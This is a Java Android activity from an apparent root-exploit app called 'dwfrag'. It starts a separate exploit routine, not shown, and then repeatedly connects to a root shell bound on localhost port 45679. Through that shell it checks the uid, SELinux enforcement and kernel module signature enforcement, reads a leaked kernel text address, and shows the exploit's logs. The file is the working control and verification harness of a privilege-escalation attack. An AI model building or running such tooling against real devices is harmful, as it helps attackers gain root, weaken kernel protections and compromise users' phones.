// SPDX-License-Identifier: GPL-3.0-or-later
package dw.frag;

import android.app.Activity;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.text.method.ScrollingMovementMethod;
import android.util.Log;
import android.util.TypedValue;
import android.view.View;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class MainActivity extends Activity {
    private TextView statusView;
    private TextView logView;
    private ScrollView scrollView;
    private final Handler ui = new Handler(Looper.getMainLooper());
    private volatile boolean alive = true;
    private String lastStatus = "";
    private String lastLog = "";

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.rgb(16, 20, 24));
        root.setPadding(dp(10), dp(8), dp(10), dp(8));

        statusView = new TextView(this);
        statusView.setText("shell: waiting\nservice: waiting\nkallsyms: waiting\nselinux: waiting\nsig_enforce: waiting");
        statusView.setTextColor(Color.rgb(180, 200, 220));
        statusView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        statusView.setTypeface(Typeface.MONOSPACE);
        statusView.setPadding(0, 0, 0, dp(6));
        root.addView(statusView);

        scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);
        logView = new TextView(this);
        logView.setTextColor(Color.rgb(220, 228, 236));
        logView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setTextIsSelectable(true);
        logView.setMovementMethod(new ScrollingMovementMethod());
        scrollView.addView(logView);
        root.addView(scrollView, new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);

        final Context app = getApplicationContext();
        try {
            new FileOutputStream(new File(getFilesDir(), "run.log"), false).close();
        } catch (Throwable ignored) {
        }
        new Thread(() -> {
            int rc = -1;
            try {
                rc = ExploitRunner.run(app);
            } catch (Throwable t) {
                ExploitRunner.rep(app, "EXCEPTION " + Log.getStackTraceString(t));
            }
            ExploitRunner.rep(app, "DONE rc=" + rc);
        }, "dwfrag-exploit").start();

        new Thread(this::monitorLoop, "dwfrag-monitor").start();
    }

    @Override
    protected void onDestroy() {
        alive = false;
        super.onDestroy();
    }

    private static class Probe {
        String shell = "waiting";
        String service = "waiting";
        String kallsyms = "waiting";
        String selinux = "waiting";
        String sig = "waiting";
        String log = "";
    }

    private void monitorLoop() {
        while (alive) {
            Probe p = probeDevice();
            String appLog = tail(new File(getFilesDir(), "run.log"), 40);
            StringBuilder sb = new StringBuilder();
            if (appLog != null && !appLog.isEmpty()) sb.append(appLog);
            if (p.log != null && !p.log.isEmpty()) {
                if (sb.length() > 0) sb.append('\n');
                sb.append(p.log);
            }
            final String status = "shell: " + p.shell + "\nservice: " + p.service
                    + "\nkallsyms: " + p.kallsyms + "\nselinux: " + p.selinux
                    + "\nsig_enforce: " + p.sig;
            final String log = sb.toString();

            ui.post(() -> {
                if (!status.equals(lastStatus)) {
                    lastStatus = status;
                    statusView.setText(status);
                }
                if (!log.equals(lastLog)) {
                    lastLog = log;
                    logView.setText(log);
                    scrollView.post(() -> scrollView.fullScroll(View.FOCUS_DOWN));
                }
            });

            try {
                Thread.sleep(1000);
            } catch (InterruptedException e) {
                break;
            }
        }
    }

    private Probe probeDevice() {
        Probe p = new Probe();
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress("127.0.0.1", 45679), 600);
            s.setSoTimeout(1500);
            String cmd = "echo __SHELL__; id; echo __ENFORCE__; getenforce; echo __SIG__; "
                    + "cat /sys/module/module/parameters/sig_enforce 2>/dev/null; echo __TEXT__; "
                    + "cat /data/local/tmp/rw/kt 2>/dev/null; echo __LOGBEGIN__; "
                    + "tail -n 50 /data/local/tmp/rw/boot_w1.log 2>/dev/null; echo __RUNLOG__; "
                    + "tail -n 25 /data/local/tmp/rw/w1_run_*.log 2>/dev/null; echo __LOGEND__\n";
            OutputStream os = s.getOutputStream();
            os.write(cmd.getBytes(StandardCharsets.UTF_8));
            os.flush();
            InputStream in = s.getInputStream();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            long deadline = System.currentTimeMillis() + 1800;
            while (System.currentTimeMillis() < deadline) {
                int n;
                try {
                    n = in.read(buf);
                } catch (java.net.SocketTimeoutException te) {
                    break;
                }
                if (n <= 0) break;
                bos.write(buf, 0, n);
                if (bos.toString("UTF-8").contains("__LOGEND__")) break;
                if (bos.size() > 131072) break;
            }
            String out = bos.toString("UTF-8");
            int logEnd = out.indexOf("__LOGEND__");
            if (logEnd < 0) return p;

            String uidSec = section(out, "__SHELL__", "__ENFORCE__");
            String enforceSec = section(out, "__ENFORCE__", "__SIG__");
            String sigSec = section(out, "__SIG__", "__TEXT__");
            String textSec = section(out, "__TEXT__", "__LOGBEGIN__");

            p.service = "127.0.0.1:45679";
            String idOut = "";
            for (String line : stripAnsi(uidSec).replace("\r", "").split("\n")) {
                String t = line.trim();
                if (t.startsWith("uid=")) {
                    idOut = t;
                    break;
                }
            }
            p.shell = !idOut.isEmpty() ? idOut : "unknown";
            String es = stripAnsi(enforceSec);
            if (es.contains("Permissive")) p.selinux = "Permissive";
            else if (es.contains("Enforcing")) p.selinux = "Enforcing";
            else p.selinux = "unknown";

            Matcher sm = Pattern.compile("(?m)^\\s*([YN])\\s*$").matcher(stripAnsi(sigSec));
            p.sig = sm.find() ? sm.group(1) : "unknown";

            Matcher tm = Pattern.compile("[0-9a-fA-F]{16}").matcher(stripAnsi(textSec));
            String text = null;
            while (tm.find()) {
                String cand = tm.group().toLowerCase();
                if (!cand.equals("0000000000000000")) {
                    text = cand;
                    break;
                }
            }
            p.kallsyms = text != null ? text : "unknown";

            int logStart = out.indexOf("__LOGBEGIN__");
            String rawLog = (logStart >= 0 && logStart + 11 < logEnd)
                    ? out.substring(logStart + "__LOGBEGIN__".length(), logEnd) : "";
            p.log = cleanLog(rawLog);
        } catch (Throwable t) {
            // root shell not ready yet
        }
        return p;
    }

    private static String section(String s, String start, String end) {
        int a = s.indexOf(start);
        if (a < 0) return "";
        a += start.length();
        int b = s.indexOf(end, a);
        if (b < 0) b = s.length();
        return s.substring(a, b);
    }

    private static String cleanLog(String log) {
        log = stripAnsi(log).replace("\u0000", "").replace("\r", "");
        StringBuilder clean = new StringBuilder();
        for (String line : log.split("\n")) {
            String t = line.trim();
            if (t.isEmpty() || t.equals("__RUNLOG__") || t.equals("__LOGBEGIN__") || t.equals("__LOGEND__")) continue;
            clean.append(line.replaceAll("\\s+$", "")).append('\n');
        }
        return clean.toString();
    }

    private static String stripAnsi(String s) {
        return s.replaceAll("\u001B\\[[0-9;]*m", "").replaceAll("\\[[0-9;]*m", "");
    }

    private static String tail(File f, int maxLines) {
        if (!f.exists()) return "";
        try (FileInputStream fis = new FileInputStream(f)) {
            byte[] data = new byte[(int) Math.min(f.length(), 16384)];
            int off = 0, n;
            while (off < data.length && (n = fis.read(data, off, data.length - off)) > 0) off += n;
            String s = new String(data, 0, off, StandardCharsets.UTF_8);
            String[] lines = s.split("\n");
            int start = Math.max(0, lines.length - maxLines);
            StringBuilder sb = new StringBuilder();
            for (int i = start; i < lines.length; i++) sb.append(lines[i]).append('\n');
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }
}
